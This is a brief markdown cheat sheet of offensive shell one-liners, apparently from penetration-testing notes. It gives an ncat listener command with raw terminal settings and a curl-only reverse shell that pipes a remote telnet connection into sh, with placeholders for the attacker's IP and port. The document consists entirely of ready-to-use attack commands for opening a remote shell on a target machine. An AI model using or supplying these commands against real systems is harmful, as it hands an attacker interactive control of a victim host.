## Listeners

Lister with proper terminal mode:
```sh
STTY_SAVE=$(stty -g); stty raw opost -echo; ncat -lv 192.168.1.104 1337; stty "$STTY_SAVE"
```

## Reverse shells

With only `curl` (requires two connections, so use `ncat -kl` for your listener):
```sh
C='curl -Ns telnet://{IP}:{PORT}'; $C </dev/null 2>&1 | sh 2>&1 | $C >/dev/null
```